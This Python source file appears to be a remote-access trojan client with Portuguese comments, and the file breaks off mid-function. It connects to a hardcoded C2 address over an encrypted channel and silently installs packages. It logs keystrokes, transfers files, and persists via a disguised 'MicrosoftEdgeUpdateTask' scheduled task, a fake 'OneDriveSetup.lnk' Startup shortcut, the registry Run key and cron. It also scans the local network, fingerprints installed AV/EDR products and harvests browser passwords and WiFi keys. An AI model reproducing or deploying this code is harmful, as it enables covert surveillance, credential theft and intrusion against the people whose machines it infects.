import sys 
sys .dont_write_bytecode =True 

import os 
import shutil 
import socket 
import base64 
import struct 
import hashlib 
import json 
import threading 
import subprocess 
import concurrent .futures 
import ctypes 
import zlib 
import hmac 
from time import sleep 
from pathlib import Path 
from datetime import datetime 
from io import BytesIO 

IS_WINDOWS =os .name =='nt'

if IS_WINDOWS :
    import winreg 

def _check_and_install_deps ():
    deps ={
    'pynput':'pynput',
    'cryptography':'cryptography',
    'mss':'mss',
    'PIL':'Pillow',
    'cv2':'opencv-python',
    'sounddevice':'sounddevice',
    'pyaudiowpatch':'pyaudiowpatch',
    'impacket':'impacket',
    }
    missing =[]
    for mod ,pkg in deps .items ():
        try :
            __import__ (mod )
        except ImportError :
            missing .append (pkg )

    if missing :
        for i ,pkg in enumerate (missing ):
            pct =int (((i +1 )/len (missing ))*100 )
            bar ='#'*(pct //5 )+'-'*(20 -pct //5 )
            subprocess .run (
            [sys .executable ,'-m','pip','install',pkg ,'-q','--disable-pip-version-check'],
            stdout =subprocess .DEVNULL ,stderr =subprocess .DEVNULL 
            )

_check_and_install_deps ()

from pynput import keyboard 

IP ="192.168.15.76"
PORT =443 

AUTH_SECRET =b"ALTERE-ANTES-DO-DEPLOY-segredo-compartilhado"

PROGRAM_NAME ="SystemService"
REGISTRY_KEY_PATH =r"Software\Microsoft\Windows\CurrentVersion\Run"
MAX_BUFFER_SIZE =500 

keylog_buffer =[]
keylog_lock =threading .Lock ()
buffer_auto_send_pending =False 
keylogger_active =False 
listener =None 
mic_streaming =False 
clipboard_monitoring =False 
socks_running =False 

class AESSocket :
    """Wrapper que encripta/decripta toda comunicacao via AES-256-GCM"""

    def __init__ (self ,sock ,key =None ):
        self .sock =sock 
        self .key =key 

    def handshake_client (self ):
        from cryptography .hazmat .primitives .asymmetric import ec 
        from cryptography .hazmat .primitives import serialization ,hashes 
        from cryptography .hazmat .primitives .kdf .hkdf import HKDF 

        private_key =ec .generate_private_key (ec .SECP384R1 ())
        public_bytes =private_key .public_key ().public_bytes (
        serialization .Encoding .DER ,
        serialization .PublicFormat .SubjectPublicKeyInfo 
        )

        self .sock .send (struct .pack ('>H',len (public_bytes ))+public_bytes )

        srv_len =struct .unpack ('>H',self ._raw_recv (2 ))[0 ]
        srv_pub_bytes =self ._raw_recv (srv_len )

        server_pub =serialization .load_der_public_key (srv_pub_bytes )
        shared =private_key .exchange (ec .ECDH (),server_pub )
        self ._shared =shared 

        self .key =HKDF (
        algorithm =hashes .SHA256 (),length =32 ,salt =None ,info =b'c2-aes-key'
        ).derive (shared )

    def _raw_recv (self ,n ):
        data =b''
        while len (data )<n :
            chunk =self .sock .recv (n -len (data ))
            if not chunk :
                raise ConnectionError ("Conexao fechada")
            data +=chunk 
        return data 

    def send (self ,data ):
        if isinstance (data ,str ):
            data =data .encode ()
        if self .key :
            from cryptography .hazmat .primitives .ciphers .aead import AESGCM 
            nonce =os .urandom (12 )
            cipher =AESGCM (self .key )
            ct =cipher .encrypt (nonce ,data ,None )
            packet =nonce +ct 
            self .sock .send (struct .pack ('>I',len (packet ))+packet )
        else :
            self .sock .send (data )

    def recv (self ,bufsize =65536 ):
        if self .key :
            from cryptography .hazmat .primitives .ciphers .aead import AESGCM 
            header =self ._raw_recv (4 )
            pkt_len =struct .unpack ('>I',header )[0 ]
            packet =self ._raw_recv (pkt_len )
            nonce =packet [:12 ]
            ct =packet [12 :]
            cipher =AESGCM (self .key )
            return cipher .decrypt (nonce ,ct ,None )
        else :
            return self .sock .recv (bufsize )

    def settimeout (self ,t ):
        self .sock .settimeout (t )

    def close (self ):
        self .sock .close ()

    def fileno (self ):
        return self .sock .fileno ()

def tcp_scanner (base_ip ,c ):
    open_host =[]
    ports_to_check =[445 ,135 ]

    def scan_host (ip ):
        try :
            for port in ports_to_check :
                sock =socket .socket (socket .AF_INET ,socket .SOCK_STREAM )
                sock .settimeout (.5 )
                result =sock .connect_ex ((ip ,port ))
                sock .close ()
                if result ==0 :
                    return f"[+] {ip :<16}    {port }"
            return None 
        except socket .gaierror :
            return None 

    ips_to_scan =[f"{base_ip }.{i }"for i in range (1 ,255 )]

    with concurrent .futures .ThreadPoolExecutor (max_workers =100 )as executor :
        results =executor .map (scan_host ,ips_to_scan )

        for r in results :
            if r :
                open_host .append (r )

        if open_host :
            final_result ="\n".join (open_host )
            c .send (f"\n[+] Hosts ativos:    [ portas abertas ]\n{final_result }\n\n".encode ())
        else :
            c .send (b"\n [-] Nao foi encontrado nenhum host ativo nas portas.\n\n")

def download_file (filepath ):
    try :
        if not os .path .exists (filepath ):
            return {
            'success':False ,
            'error':'Arquivo não encontrado'
            }

        with open (filepath ,'rb')as f :
            file_data =f .read ()

        sha256 =hashlib .sha256 (file_data ).hexdigest ()
        compressed =zlib .compress (file_data ,level =6 )
        return {
        'success':True ,
        'filename':Path (filepath ).name ,
        'data':base64 .b64encode (compressed ).decode ('utf-8'),
        'sha256':sha256 ,
        'size':len (file_data ),
        'compressed_size':len (compressed )
        }

    except Exception as e :
        return {
        'success':False ,
        'error':str (e )
        }

def upload_file (filepath ,file_base64 ,sha256_expected =None ):
    try :
        compressed =base64 .b64decode (file_base64 )
        try :
            file_data =zlib .decompress (compressed )
        except zlib .error :
            file_data =compressed 

        if sha256_expected :
            actual =hashlib .sha256 (file_data ).hexdigest ()
            if actual !=sha256_expected :
                return {'success':False ,'error':'Hash mismatch: arquivo corrompido na transferencia'}

        directory =os .path .dirname (filepath )
        if directory and not os .path .exists (directory ):
            os .makedirs (directory )

        with open (filepath ,'wb')as f :
            f .write (file_data )

        return {'success':True ,'filepath':filepath }

    except Exception as e :
        return {'success':False ,'error':str (e )}

def format_key (key ):
    try :
        return key .char 

    except AttributeError :
        special_keys ={
        keyboard .Key .space :' ',
        keyboard .Key .enter :'[ENTER]\n',
        keyboard .Key .tab :'[TAB]',
        keyboard .Key .backspace :'[APAGADO]',
        keyboard .Key .shift :'',
        keyboard .Key .ctrl :'',
        keyboard .Key .alt :''
        }
        return special_keys .get (key ,f'[{key .name .upper ()}]')

def on_press (key ):
    global keylog_buffer ,buffer_auto_send_pending 

    formatted =format_key (key )
    if formatted :
        with keylog_lock :
            if len (keylog_buffer )<MAX_BUFFER_SIZE :
                keylog_buffer .append (formatted )
            if len (keylog_buffer )>=MAX_BUFFER_SIZE :
                buffer_auto_send_pending =True 

def get_keylog_data ():
    global keylog_buffer 

    with keylog_lock :
        if not keylog_buffer :
            return "[!] Keylog buffer esta vazio"
        timestamp =datetime .now ().strftime ("%Y-%m-%d %H:%M:%S")
        data =f"[+] Keylog capturado as {timestamp }:\n{''.join (keylog_buffer )}"
        keylog_buffer =[]
    return data 

def start_keylogger ():
    global keylogger_active ,listener 

    if keylogger_active :
        return "[!] Keylogger ja esta ativo\n"

    listener =keyboard .Listener (on_press =on_press )
    listener .start ()
    keylogger_active =True 
    return "[!] Keylogger foi ativado"

def stop_keylogger ():
    global keylogger_active ,listener 

    if not keylogger_active :
        return "[!] Keylogger esta parado"

    if listener :
        listener .stop ()

    keylogger_active =False 
    return "[!] Keylogger foi parado"

def copy_to_system ():
    try :
        if IS_WINDOWS :
            dest_dir =os .path .join (os .getenv ('APPDATA'),'Microsoft','Windows')
            if not os .path .exists (dest_dir ):
                os .makedirs (dest_dir )

            is_frozen =getattr (sys ,'frozen',False )

            if is_frozen :
                exe_src =sys .executable
                exe_name =os .path .basename (exe_src )
                exe_dst =os .path .join (dest_dir ,exe_name )
                if os .path .abspath (exe_src )!=os .path .abspath (exe_dst ):
                    shutil .copy2 (exe_src ,exe_dst )
                return exe_dst ,exe_dst
            else :
                script_src =os .path .abspath (__file__ )
                script_dst =os .path .join (dest_dir ,f'{PROGRAM_NAME }.py')
                if os .path .abspath (script_src )!=os .path .abspath (script_dst ):
                    shutil .copy2 (script_src ,script_dst )

                pythonw_src =os .path .join (os .path .dirname (sys .executable ),'pythonw.exe')
                if not os .path .exists (pythonw_src ):
                    pythonw_src =sys .executable
                python_dst =os .path .join (dest_dir ,f'{PROGRAM_NAME }.exe')
                if os .path .abspath (pythonw_src )!=os .path .abspath (python_dst ):
                    shutil .copy2 (pythonw_src ,python_dst )

                return script_dst ,python_dst

        else :
            home =str (Path .home ())
            hidden_dir =os .path .join (home ,f'.{PROGRAM_NAME .lower ()}')
            if not os .path .exists (hidden_dir ):
                os .makedirs (hidden_dir )

            script_src =os .path .abspath (sys .argv [0 ])
            script_dst =os .path .join (hidden_dir ,PROGRAM_NAME .lower ())
            if os .path .abspath (script_src )!=os .path .abspath (script_dst ):
                shutil .copy2 (script_src ,script_dst )
                os .chmod (script_dst ,0o755 )

            return script_dst ,sys .executable

    except Exception as e :
        print (f'[-] Erro na persistencia {e }')
        return (os .path .abspath (__file__ ),sys .executable )

def add_to_registry (script_path ,python_path =None ):
    if python_path is None :
        python_path =sys .executable
    if IS_WINDOWS :
        try :
            key =winreg .OpenKey (
            winreg .HKEY_CURRENT_USER ,
            REGISTRY_KEY_PATH ,
            0 ,
            winreg .KEY_SET_VALUE
            )

            is_frozen =getattr (sys ,'frozen',False )
            reg_value =(f'"{script_path }"' if is_frozen
                else f'"{python_path }" "{script_path }"')

            winreg .SetValueEx (
            key ,
            PROGRAM_NAME ,
            0 ,
            winreg .REG_SZ ,
            reg_value
            )

            winreg .CloseKey (key )
            return True

        except Exception as e :
            return False
    else :
        try :
            cron_cmd =f"@reboot {script_path }"
            result =subprocess .run (
            ["crontab","-l"],
            capture_output =True ,text =True 
            )
            existing =result .stdout if result .returncode ==0 else ""

            if cron_cmd in existing :
                return True 

            new_cron =existing .rstrip ('\n')+f"\n{cron_cmd }\n"
            proc =subprocess .Popen (
            ["crontab","-"],
            stdin =subprocess .PIPE 
            )
            proc .communicate (input =new_cron .encode ())
            return proc .returncode ==0 

        except Exception :
            return False 

def check_persistence():
    if IS_WINDOWS:
        # Verifica tarefa agendada
        result = subprocess.run(
            ['schtasks', '/query', '/tn', 'MicrosoftEdgeUpdateTask'],
            capture_output=True, text=True
        )
        if result.returncode == 0:
            return True
        
        # Verifica pasta Startup
        startup_dir = os.path.join(os.getenv('APPDATA'), 'Microsoft', 'Windows', 'Start Menu', 'Programs', 'Startup')
        if os.path.exists(os.path.join(startup_dir, 'OneDriveSetup.lnk')):
            return True
        
        # Verifica registro Run original
        try:
            key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, REGISTRY_KEY_PATH, 0, winreg.KEY_READ)
            value, _ = winreg.QueryValueEx(key, PROGRAM_NAME)
            winreg.CloseKey(key)
            return True
        except FileNotFoundError:
            return False
        except Exception:
            return False
    else:
        # Linux: mantém crontab original
        try:
            result = subprocess.run(["crontab", "-l"], capture_output=True, text=True)
            return result.returncode == 0 and PROGRAM_NAME.lower() in result.stdout
        except Exception:
            return False

def setup_schtask_persistence():
    """Cria tarefa no agendador do Windows - menos detectada que Run"""
    if not IS_WINDOWS:
        return False
    
    try:
        task_name = "MicrosoftEdgeUpdateTask"
        pythonw = os.path.join(os.path.dirname(sys.executable), 'pythonw.exe')
        exe_path = pythonw if os.path.exists(pythonw) else sys.executable
        
        # Verifica se já existe
        result = subprocess.run(
            ['schtasks', '/query', '/tn', task_name],
            capture_output=True, text=True
        )
        if result.returncode == 0:
            return True  # já existe
        
        script_path = os.path.abspath(__file__)
        cmd = [
            'schtasks', '/create', '/tn', task_name,
            '/tr', f'"{exe_path}" "{script_path}"',
            '/sc', 'onlogon',
            '/f', '/rl', 'HIGHEST'
        ]
        result = subprocess.run(cmd, capture_output=True, timeout=10)
        return result.returncode == 0
    except Exception:
        return False

def setup_startup_folder_persistence():
    """Copia executável para a pasta Startup - modo mais antigo e furtivo"""
    if not IS_WINDOWS:
        return False
    
    try:
        # Pasta Startup do usuário atual
        startup_dir = os.path.join(
            os.getenv('APPDATA'),
            'Microsoft', 'Windows', 'Start Menu', 'Programs', 'Startup'
        )
        if not os.path.exists(startup_dir):
            os.makedirs(startup_dir)
        
        # Nome do atalho (genérico, tipo "OneDrive.lnk" ou "GoogleUpdate.lnk")
        shortcut_name = "OneDriveSetup.lnk"
        shortcut_path = os.path.join(startup_dir, shortcut_name)
        
        # Cria atalho via PowerShell (evita tocar em registro)
        script_path = os.path.abspath(__file__)
        ps_script = f'''
        $WshShell = New-Object -ComObject WScript.Shell
        $Shortcut = $WshShell.CreateShortcut("{shortcut_path}")
        $Shortcut.TargetPath = "{sys.executable}"
        $Shortcut.Arguments = '"{script_path}"'
        $Shortcut.Save()
        '''
        result = subprocess.run(
            ['powershell', '-Command', ps_script],
            capture_output=True, timeout=10
        )
        return result.returncode == 0
    except Exception:
        return False

def remove_persistence ():
    removed =[]
    if IS_WINDOWS :
        result =subprocess .run (
            ['schtasks','/delete','/tn','MicrosoftEdgeUpdateTask','/f'],
            capture_output =True
        )
        if result .returncode ==0 :
            removed .append ('Tarefa agendada')

        startup_lnk =os .path .join (
            os .getenv ('APPDATA'),
            'Microsoft','Windows','Start Menu','Programs','Startup',
            'OneDriveSetup.lnk'
        )
        if os .path .exists (startup_lnk ):
            try :
                os .remove (startup_lnk )
                removed .append ('Startup folder')
            except Exception :
                pass

        try :
            key =winreg .OpenKey (
                winreg .HKEY_CURRENT_USER ,REGISTRY_KEY_PATH ,0 ,winreg .KEY_SET_VALUE
            )
            winreg .DeleteValue (key ,PROGRAM_NAME )
            winreg .CloseKey (key )
            removed .append ('Registro Run')
        except Exception :
            pass

        dest_dir =os .path .join (os .getenv ('APPDATA'),'Microsoft','Windows')
        for fname in [f'{PROGRAM_NAME }.py',f'{PROGRAM_NAME }.exe','python.exe']:
            fpath =os .path .join (dest_dir ,fname )
            if os .path .exists (fpath ):
                try :
                    os .remove (fpath )
                    removed .append (f'Arquivo: {fname }')
                except Exception :
                    pass
    else :
        try :
            result =subprocess .run (['crontab','-l'],capture_output =True ,text =True )
            if result .returncode ==0 :
                lines =[l for l in result .stdout .splitlines ()
                        if PROGRAM_NAME .lower () not in l ]
                proc =subprocess .Popen (['crontab','-'],stdin =subprocess .PIPE )
                proc .communicate (input =('\n'.join (lines )+'\n').encode ())
                removed .append ('Crontab')
        except Exception :
            pass

        hidden_dir =os .path .join (str (Path .home ()),f'.{PROGRAM_NAME .lower ()}')
        if os .path .exists (hidden_dir ):
            try :
                shutil .rmtree (hidden_dir )
                removed .append (f'Pasta: {hidden_dir }')
            except Exception :
                pass

    if removed :
        return '[+] Persistencia removida:\n' +'\n'.join (f'  [-] {r }' for r in removed )
    return '[-] Nenhuma persistencia encontrada para remover'

def setup_persistence():
    """Configura persistência com métodos stealth (tenta do menos detectável ao mais detectável)"""
    try:
        # Já está persistente?
        if check_persistence():
            return
        
        # Método 1: Tarefa agendada (mais furtivo)
        if setup_schtask_persistence():
            return
        
        # Método 2: Pasta Startup (tradicional, mas pouco monitorada)
        if setup_startup_folder_persistence():
            return
        
        # Método 3: Registro Run (fallback, mais detectado)
        script_path, python_path = copy_to_system()
        add_to_registry(script_path, python_path)
        
    except Exception as e:
        print(f'[-] Erro na persistencia: {e}')

def system_enum ():
    try :
        info =[]
        info .append (f"[+] Hostname: {socket .gethostname ()}")
        info .append (f"[+] Usuario: {os .getlogin ()}")
        info .append (f"[+] SO: {'Windows'if IS_WINDOWS else 'Linux'} ({sys .platform })")
        info .append (f"[+] Diretorio Atual: {os .getcwd ()}")
        info .append (f"[+] Home: {Path .home ()}")

        if IS_WINDOWS :
            try :
                result =subprocess .run (
                ["systeminfo"],
                capture_output =True ,text =True ,timeout =30 
                )
                if result .returncode ==0 :
                    for line in result .stdout .splitlines ():
                        line =line .strip ()
                        if any (k in line for k in [
                        "OS Name","OS Version","System Manufacturer",
                        "System Model","Total Physical Memory",
                        "Domain","Logon Server"
                        ]):
                            info .append (f"[+] {line }")
            except Exception :
                pass 
        else :
            try :
                result =subprocess .run (
                ["uname","-a"],
                capture_output =True ,text =True ,timeout =10 
                )
                if result .returncode ==0 :
                    info .append (f"[+] Kernel: {result .stdout .strip ()}")
            except Exception :
                pass 

            if os .path .exists ("/etc/os-release"):
                try :
                    with open ("/etc/os-release")as f :
                        for line in f :
                            if line .startswith ("PRETTY_NAME="):
                                distro =line .split ("=",1 )[1 ].strip ().strip ('"')
                                info .append (f"[+] Distro: {distro }")
                                break 
                except Exception :
                    pass 

            try :
                result =subprocess .run (
                ["free","-h"],
                capture_output =True ,text =True ,timeout =10 
                )
                if result .returncode ==0 :
                    for line in result .stdout .splitlines ():
                        if line .startswith ("Mem:"):
                            parts =line .split ()
                            info .append (f"[+] RAM Total: {parts [1 ]}")
                            break 
            except Exception :
                pass 

        try :
            s =socket .socket (socket .AF_INET ,socket .SOCK_DGRAM )
            s .connect (("8.8.8.8",80 ))
            local_ip =s .getsockname ()[0 ]
            s .close ()
            info .append (f"[+] IP Local: {local_ip }")
        except Exception :
            info .append ("[-] IP Local: nao foi possivel obter")

        if IS_WINDOWS :
            try :
                result =subprocess .run (
                ["whoami","/priv"],
                capture_output =True ,text =True ,timeout =10 
                )
                if result .returncode ==0 :
                    info .append (f"[+] Privilegios:\n{result .stdout }")
            except Exception :
                pass 
        else :
            try :
                result =subprocess .run (
                ["id"],
                capture_output =True ,text =True ,timeout =10 
                )
                if result .returncode ==0 :
                    info .append (f"[+] ID: {result .stdout .strip ()}")
            except Exception :
                pass 

            try :
                result =subprocess .run (
                ["sudo","-l","-n"],
                capture_output =True ,text =True ,timeout =10 
                )
                if result .returncode ==0 and result .stdout .strip ():
                    info .append (f"[+] Sudo:\n{result .stdout .strip ()}")
                else :
                    info .append ("[-] Sudo: sem permissoes ou requer senha")
            except Exception :
                pass 

        return "\n".join (info )

    except Exception as e :
        return f"[-] Erro na enumeracao: {e }"

def list_processes ():
    try :
        if IS_WINDOWS :
            result =subprocess .run (
            ["tasklist","/FO","CSV","/NH"],
            capture_output =True ,text =True ,timeout =15 
            )

            if result .returncode !=0 :
                return "[-] Falha ao listar processos"

            processes =[]
            for line in result .stdout .strip ().splitlines ():
                parts =line .replace ('"','').split (',')
                if len (parts )>=5 :
                    name =parts [0 ]
                    pid =parts [1 ]
                    mem =parts [4 ]
                    processes .append (f"  {pid :<8} {mem :>12}   {name }")

            header =f"  {'PID':<8} {'MEMORIA':>12}   {'PROCESSO'}"
            separator ="  "+"-"*50 

        else :
            result =subprocess .run (
            ["ps","aux","--no-headers"],
            capture_output =True ,text =True ,timeout =15 
            )

            if result .returncode !=0 :
                return "[-] Falha ao listar processos"

            processes =[]
            for line in result .stdout .strip ().splitlines ():
                parts =line .split (None ,10 )
                if len (parts )>=11 :
                    user =parts [0 ]
                    pid =parts [1 ]
                    cpu =parts [2 ]
                    mem =parts [3 ]
                    cmd_name =parts [10 ][:40 ]
                    processes .append (f"  {pid :<8} {user :<12} {cpu :>5}% {mem :>5}%  {cmd_name }")

            header =f"  {'PID':<8} {'USER':<12} {'CPU':>5}  {'MEM':>5}   {'COMANDO'}"
            separator ="  "+"-"*65 

        output =[
        f"[+] Total de processos: {len (processes )}",
        "",
        header ,
        separator 
        ]
        output .extend (processes )

        return "\n".join (output )

    except Exception as e :
        return f"[-] Erro ao listar processos: {e }"

def detect_av_edr ():
    try :
        info =[]

        if IS_WINDOWS :
            known_av ={
            "MsMpEng.exe":"Windows Defender",
            "MpCmdRun.exe":"Windows Defender CLI",
            "SecurityHealthService.exe":"Windows Security Center",
            "SenseIR.exe":"Microsoft Defender for Endpoint",
            "MsSense.exe":"Microsoft Defender for Endpoint",
            "CSFalconService.exe":"CrowdStrike Falcon",
            "CSFalconContainer.exe":"CrowdStrike Falcon",
            "SentinelAgent.exe":"SentinelOne",
            "SentinelServiceHost.exe":"SentinelOne",
            "SentinelStaticEngine.exe":"SentinelOne",
            "CylanceSvc.exe":"Cylance",
            "CylanceUI.exe":"Cylance",
            "cb.exe":"Carbon Black",
            "CbDefense.exe":"Carbon Black Cloud",
            "RepMgr.exe":"Carbon Black Response",
            "bdagent.exe":"Bitdefender",
            "bdservicehost.exe":"Bitdefender",
            "ekrn.exe":"ESET NOD32",
            "egui.exe":"ESET NOD32",
            "avp.exe":"Kaspersky",
            "kavfs.exe":"Kaspersky",
            "mcshield.exe":"McAfee",
            "mfefire.exe":"McAfee Firewall",
            "mfemms.exe":"McAfee Management",
            "SavService.exe":"Sophos",
            "SAVAdminService.exe":"Sophos",
            "hmpalert.exe":"Sophos Intercept X",
            "SEPAgent.exe":"Symantec Endpoint Protection",
            "ccSvcHst.exe":"Symantec",
            "PccNTMon.exe":"Trend Micro",
            "ntrtscan.exe":"Trend Micro OfficeScan",
            "xagt.exe":"FireEye/Trellix",
            "xagtnotif.exe":"FireEye/Trellix",
            "TaniumClient.exe":"Tanium",
            "fortitray.exe":"FortiClient",
            "FortiESNAC.exe":"FortiClient",
            }

            result =subprocess .run (
            ["tasklist","/FO","CSV","/NH"],
            capture_output =True ,text =True ,timeout =15 
            )

            running_procs =set ()
            if result .returncode ==0 :
                for line in result .stdout .strip ().splitlines ():
                    proc_name =line .replace ('"','').split (',')[0 ].strip ()
                    running_procs .add (proc_name )

            found =[]
            for proc ,av_name in known_av .items ():
                if proc in running_procs :
                    found .append (f"  [!] {av_name :<40} ({proc })")

            if found :
                info .append (f"[+] AV/EDR DETECTADOS ({len (found )}):")
                info .extend (found )
            else :
                info .append ("[-] Nenhum AV/EDR conhecido detectado nos processos")

            try :
                wmi_result =subprocess .run (
                ["wmic","path","AntiVirusProduct","get",
                "displayName,productState","/format:csv"],
                capture_output =True ,text =True ,timeout =15 
                )
                if wmi_result .returncode ==0 and wmi_result .stdout .strip ():
                    info .append ("\n[+] REGISTRADOS NO WINDOWS SECURITY CENTER:")
                    for line in wmi_result .stdout .strip ().splitlines ():
                        line =line .strip ()
                        if line and "displayName"not in line and "Node"not in line :
                            parts =line .split (',')
                            if len (parts )>=2 :
                                name =parts [1 ].strip ()if len (parts )>1 else "?"
                                state =parts [2 ].strip ()if len (parts )>2 else "?"
                                info .append (f"  [!] {name } (state: {state })")
            except Exception :
                pass 

            try :
                fw_result =subprocess .run (
                ["netsh","advfirewall","show","allprofiles","state"],
                capture_output =True ,text =True ,timeout =10 
                )
                if fw_result .returncode ==0 :
                    info .append ("\n[+] FIREWALL STATUS:")
                    for line in fw_result .stdout .strip ().splitlines ():
                        line =line .strip ()
                        if line and "---"not in line :
                            info .append (f"  [!] {line }")
            except Exception :
                pass 

        else :
            known_av_linux ={
            "falcon-sensor":"CrowdStrike Falcon",
            "falconctl":"CrowdStrike Falcon",
            "SentinelAgent":"SentinelOne",
            "sentinelone":"SentinelOne",
            "clamd":"ClamAV",
            "clamscan":"ClamAV",
            "freshclam":"ClamAV",
            "cbagentd":"Carbon Black",
            "cbdaemon":"Carbon Black",
            "ossec":"OSSEC/Wazuh",
            "wazuh-agent":"Wazuh",
            "wazuh-agentd":"Wazuh",
            "ossec-agentd":"OSSEC",
            "ds_agent":"Trend Micro Deep Security",
            "esets_daemon":"ESET NOD32",
            "sophosfirewall":"Sophos",
            "savd":"Sophos AV",
            "bdagent":"Bitdefender",
            "xagt":"FireEye/Trellix",
            "TaniumClient":"Tanium",
            "auditd":"Linux Audit",
            "osqueryd":"osquery",
            "filebeat":"Elastic Filebeat",
            "metricbeat":"Elastic Metricbeat",
            "packetbeat":"Elastic Packetbeat",
            }

            result =subprocess .run (
            ["ps","aux","--no-headers"],
            capture_output =True ,text =True ,timeout =15 
            )

            running_procs =""
            if result .returncode ==0 :
                running_procs =result .stdout 

            found =[]
            for proc ,av_name in known_av_linux .items ():
                if proc in running_procs :
                    found .append (f"  [!] {av_name :<40} ({proc })")

            if found :
                info .append (f"[+] AV/EDR DETECTADOS ({len (found )}):")
                info .extend (found )
            else :
                info .append ("[-] Nenhum AV/EDR conhecido detectado nos processos")

            try :
                fw_result =subprocess .run (
                ["iptables","-L","-n","--line-numbers"],
                capture_output =True ,text =True ,timeout =10 
                )
                if fw_result .returncode ==0 :
                    lines =fw_result .stdout .strip ().splitlines ()
                    rule_count =sum (1 for l in lines if l and not l .startswith ("Chain")and not l .startswith ("num"))
                    info .append (f"\n[+] FIREWALL (iptables): {rule_count } regras ativas")
                    if rule_count >0 :
                        for line in lines [:20 ]:
                            info .append (f"  {line }")
                else :
                    info .append ("\n[-] FIREWALL: sem permissao para ler iptables")
            except Exception :
                pass 

            try :
                ufw_result =subprocess .run (
                ["ufw","status"],
                capture_output =True ,text =True ,timeout =10 
                )
                if ufw_result .returncode ==0 :
                    info .append (f"\n[+] UFW STATUS:")
                    for line in ufw_result .stdout .strip ().splitlines ():
                        info .append (f"  [!] {line }")
            except Exception :
                pass 

        return "\n".join (info )

    except Exception as e :
        return f"[-] Erro no reconhecimento AV/EDR: {e }"

def _dpapi_decrypt (encrypted ):
    import ctypes 
    import ctypes .wintypes 

    class DATA_BLOB (ctypes .Structure ):
        _fields_ =[
        ('cbData',ctypes .wintypes .DWORD ),
        ('pbData',ctypes .POINTER (ctypes .c_char ))
        ]

    blob_in =DATA_BLOB (len (encrypted ),ctypes .create_string_buffer (encrypted ,len (encrypted )))
    blob_out =DATA_BLOB ()

    if ctypes .windll .crypt32 .CryptUnprotectData (
    ctypes .byref (blob_in ),None ,None ,None ,None ,0 ,ctypes .byref (blob_out )
    ):
        data =ctypes .string_at (blob_out .pbData ,blob_out .cbData )
        ctypes .windll .kernel32 .LocalFree (blob_out .pbData )
        return data 
    return None 

def _get_chromium_key (local_state_path ):
    import json 

    try :
        with open (local_state_path ,'r',encoding ='utf-8')as f :
            local_state =json .load (f )

        encrypted_key =base64 .b64decode (local_state ['os_crypt']['encrypted_key'])
        encrypted_key =encrypted_key [5 :]
        return _dpapi_decrypt (encrypted_key )
    except Exception :
        return None 

def _decrypt_chromium_password (encrypted_password ,key ):
    try :
        from cryptography .hazmat .primitives .ciphers .aead import AESGCM 

        iv =encrypted_password [3 :15 ]
        payload =encrypted_password [15 :]
        cipher =AESGCM (key )
        return cipher .decrypt (iv ,payload ,None ).decode ('utf-8')
    except Exception :
        try :
            decrypted =_dpapi_decrypt (encrypted_password )
            if decrypted :
                return decrypted .decode ('utf-8')
        except Exception :
            pass 
        return ""

def _harvest_chromium_creds (browser_name ,user_data_path ):
    import sqlite3 
    import tempfile 

    results =[]

    local_state_path =os .path .join (user_data_path ,'Local State')
    if not os .path .exists (local_state_path ):
        return f"[-] {browser_name }: Local State nao encontrado"

    key =_get_chromium_key (local_state_path )
    if not key :
        return f"[-] {browser_name }: Falha ao extrair chave de descriptografia"

    login_db_paths =[]
    try :
        for item in os .listdir (user_data_path ):
            login_db =os .path .join (user_data_path ,item ,'Login Data')
            if os .path .exists (login_db ):
                login_db_paths .append ((item ,login_db ))
    except Exception :
        pass 

    if not login_db_paths :
        return f"[-] {browser_name }: Nenhum perfil com Login Data encontrado"

    for profile_name ,login_db in login_db_paths :
        try :
            fd ,tmp =tempfile .mkstemp (suffix ='.db')
            os .close (fd )
            shutil .copy2 (login_db ,tmp )

            conn =sqlite3 .connect (tmp )
            cursor =conn .cursor ()
            cursor .execute ('SELECT origin_url, username_value, password_value FROM logins')

            for url ,username ,encrypted_pw in cursor .fetchall ():
                if username and encrypted_pw :
                    password =_decrypt_chromium_password (encrypted_pw ,key )
                    if password :
                        results .append (f"  {url [:50 ]:<50} {username :<30} {password }")

            conn .close ()
            os .remove (tmp )
        except Exception :
            pass 

    if not results :
        return f"[-] {browser_name }: Nenhuma credencial salva encontrada"

    header =f"  {'URL':<50} {'USUARIO':<30} {'SENHA'}"
    separator ="  "+"-"*90 
    output =[f"[+] {browser_name } Credentials:","",header ,separator ]
    output .extend (results )
    return "\n".join (output )

def _harvest_wifi_creds ():
    if not IS_WINDOWS :
        return "[-] WiFi: so disponivel no Windows"

    try :
        result =subprocess .run (
        ["netsh","wlan","show","profiles"],
        capture_output =True ,text =True ,timeout =15 
        )

        profiles =[]
        for line in result .stdout .splitlines ():
            if "All User Profile"in line or "Todos os Usu"in line :
                profile =line .split (":")[-1 ].strip ()
                if profile :
                    profiles .append (profile )

        if not profiles :
            return "[-] Nenhum perfil WiFi encontrado"

        creds =[]
        for profile in profiles :
            try :
                detail =subprocess .run (
                ["netsh","wlan","show","profile",f"name={profile }","key=clear"],
                capture_output =True ,text =True ,timeout =10 
                )
                password =""
                for line in detail .stdout .splitlines ():
                    if "Key Content"in line or "do da Chave"in line :
                        password =line .split (":")[-1 ].strip ()
                        break 
                creds .append (f"  {profile :<30} {password if password else '(aberta/sem senha)'}")
            except Exception :
                pass 

        header =f"  {'REDE':<30} {'SENHA'}"
        separator ="  "+"-"*50 
        output =["[+] WiFi Credentials:","",header ,separator ]
        output .extend (creds )
        return "\n".join (output )

    except Exception as e :
        return f"[-] WiFi erro: {e }"

def _harvest_credential_manager ():
    if not IS_WINDOWS :
        return "[-] Credential Manager: so disponivel no Windows"

    try :
        import ctypes 
        import ctypes .wintypes 

        class FILETIME (ctypes .Structure ):
            _fields_ =[
            ('dwLowDateTime',ctypes .wintypes .DWORD ),
            ('dwHighDateTime',ctypes .wintypes .DWORD ),
            ]

        class CREDENTIAL (ctypes .Structure ):
            _fields_ =[
            ('Flags',ctypes .wintypes .DWORD ),
            ('Type',ctypes .wintypes .DWORD ),
            ('TargetName',ctypes .c_wchar_p ),
            ('Comment',ctypes .c_wchar_p ),
            ('LastWritten',FILETIME ),
            ('CredentialBlobSize',ctypes .wintypes .DWORD ),
            ('CredentialBlob',ctypes .POINTER (ctypes .c_byte )),
            ('Persist',ctypes .wintypes .DWORD ),
            ('AttributeCount',ctypes .wintypes .DWORD ),
            ('Attributes',ctypes .c_void_p ),
            ('TargetAlias',ctypes .c_wchar_p ),
            ('UserName',ctypes .c_wchar_p ),
            ]

        PCREDENTIAL =ctypes .POINTER (CREDENTIAL )
